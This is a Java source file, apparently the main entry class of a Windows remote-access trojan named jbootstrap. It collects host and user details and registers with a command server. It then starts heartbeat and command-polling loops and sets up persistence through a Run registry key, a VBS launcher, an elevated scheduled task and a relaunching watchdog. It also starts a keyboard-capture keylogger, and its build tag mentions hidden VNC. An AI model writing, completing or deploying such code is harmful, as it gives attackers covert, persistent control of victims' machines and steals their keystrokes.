package dev.jbootstrap.payload;

import java.nio.file.Files;
import java.nio.file.Path;
import java.util.concurrent.CountDownLatch;

import dev.jbootstrap.payload.admin.AdminRights;
import dev.jbootstrap.payload.admin.HostInfo;
import dev.jbootstrap.payload.api.ApiClient;
import dev.jbootstrap.payload.api.ApiConfig;
import dev.jbootstrap.payload.api.BootDiag;
import dev.jbootstrap.payload.api.CommandPoller;
import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.HeartbeatService;
import dev.jbootstrap.payload.api.HttpProxy;
import dev.jbootstrap.payload.api.PayloadSession;
import dev.jbootstrap.payload.api.SystemInfo;
import dev.jbootstrap.payload.install.AgentWatchdog;
import dev.jbootstrap.payload.install.Autostart;
import dev.jbootstrap.payload.install.InstallHome;
import dev.jbootstrap.payload.keyboard.KeyboardCapture;

/**
 * Payload entry: register → heartbeat/poll → durable keep-alive.
 * Process lifetime does NOT depend on keyboard hook or jbootstrap.exe.
 */
public final class OpenRoaming {

    private static final String BUILD = "1.0.52-hvnc-window-paint";

    private OpenRoaming() {}

    public static void main(String[] args) throws Exception {
        Path stateDir;
        String stateProp = System.getProperty("jbootstrap.stateDir", "").trim();
        if (!stateProp.isEmpty()) {
            stateDir = Path.of(stateProp);
        } else {
            try {
                stateDir = InstallHome.home().resolve("state");
            } catch (Exception e) {
                stateDir = resolveRoaming().resolve("jbootstrap-state");
            }
        }
        BootDiag.init(stateDir);
        // One-time migrate client.id from legacy jbootstrap-state if present.
        try {
            Path legacy = resolveRoaming().resolve("jbootstrap-state").resolve("client.id");
            Path neu = stateDir.resolve("client.id");
            if (Files.isRegularFile(legacy) && !Files.isRegularFile(neu)) {
                Files.createDirectories(stateDir);
                Files.copy(legacy, neu);
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        BootDiag.log("main start java=" + System.getProperty("java.version")
                + " os=" + System.getProperty("os.name")
                + " build=" + BUILD);
        // Before any HTTPS-via-proxy: JDK blocks Basic CONNECT auth by default.
        HttpProxy.enableTunnelBasicAuth();
        BootDiag.log("effective baseUrl=" + ApiConfig.baseUrl()
                + " ownerId=" + ApiConfig.ownerId()
                + " configured=" + ApiConfig.isConfigured());
        // Install layout (exe copy + identity + optional VBS) lives in Java —
        // Rust only downloads JRE and starts this process.
        try {
            Path installedExe = InstallHome.ensureLauncherInstalled();
            BootDiag.log("launcher installed=" + (installedExe == null ? "none" : installedExe));
            Path home = InstallHome.home();
            Path jar = InstallHome.jar();
            Path jarDir = jar != null ? jar.getParent() : null;
            ApiConfig.persistIdentity(home, jarDir);
            Path vbs = InstallHome.ensureJavaLauncherVbs();
            BootDiag.log("identity persisted; vbs=" + (vbs == null ? "none" : vbs));
        } catch (Exception e) {
            BootDiag.log("identity persist failed: " + e.getMessage());
        }
        HttpProxy.Spec proxy = HttpProxy.resolve();
        BootDiag.log("proxy=" + (proxy == null ? "direct (no jbootstrap.proxy / HTTP_PROXY)" : proxy.display));
        BootDiag.log("stateDir=" + stateDir.toAbsolutePath());

        SystemInfo info = SystemInfo.collect(stateDir);
        info.printSummary();
        BootDiag.log("clientId=" + info.clientId()
                + " host=" + info.hostname() + "/" + info.username()
                + " ip=" + info.localIp());

        PayloadSession.init(info);
        // Consume elevate markers / --persist-admin before services start
        AdminRights.handleBootFlags(args);
        BootDiag.log("HostInfo.start…");
        HostInfo.start();
        BootDiag.log("HostInfo done elevated=" + AdminRights.isElevated()
                + " fg=" + HostInfo.current().fgProcess());

        BootDiag.log("register…");
        ApiClient.register(info);
        BootDiag.log("register returned");

        // Refresh optional javaw fallback script (autostart prefers the installed exe)
        try {
            Path vbs = InstallHome.ensureJavaLauncherVbs();
            BootDiag.log("java launcher vbs=" + (vbs == null ? "none" : vbs));
        } catch (Exception e) {
            BootDiag.log("java launcher vbs failed: " + e.getMessage());
        }

        // If Highest schtask exists, do not re-add unelevated HKCU Run
        if (AdminRights.hasElevatedTask()) {
            BootDiag.log("elevated task present — skipping HKCU Run self-heal");
            try {
                Autostart.remove();
            } catch (Exception ignored) {
                /* ignore */
            }
        } else {
            Autostart.ensureInstalled();
        }

        DevLog.start(info.clientId());
        HeartbeatService.start(info.clientId());
        CommandPoller.start(info.clientId());
        // Java-side supervisor: separate JVM relaunches us if we die (chrome kill, crash, …).
        AgentWatchdog.ensureStarted();
        BootDiag.log("services started — heartbeat/poll running build=" + BUILD);
        DevLog.info("boot", "payload online build=" + BUILD
                + " watchdog=on"
                + " " + info.hostname() + "/" + info.username()
                + " elevated=" + AdminRights.isElevated()
                + " task=" + AdminRights.hasElevatedTask());

        Path roaming = resolveRoaming();
        Files.createDirectories(roaming);
        System.out.println("Roaming: " + roaming.toAbsolutePath());

        // Keyboard is optional — never own process lifetime
        try {
            KeyboardCapture.start();
        } catch (Throwable t) {
            BootDiag.log("KeyboardCapture failed: " + t.getMessage());
            DevLog.warn("boot", "keyboard unavailable: " + t.getMessage());
        }

        parkForever();
    }

    /** Durable park: survives keyboard hook failure and keeps daemon services alive. */
    private static void parkForever() throws InterruptedException {
        CountDownLatch latch = new CountDownLatch(1);
        Runtime.getRuntime().addShutdownHook(new Thread(latch::countDown, "shutdown-unpark"));
        BootDiag.log("parkForever — agent keep-alive");
        latch.await();
    }

    static Path resolveRoaming() {
        String appData = System.getenv("APPDATA");
        if (appData != null && !appData.isBlank()) {
            return Path.of(appData);
        }
        String home = System.getProperty("user.home", ".");
        return Path.of(home, ".config");
    }
}
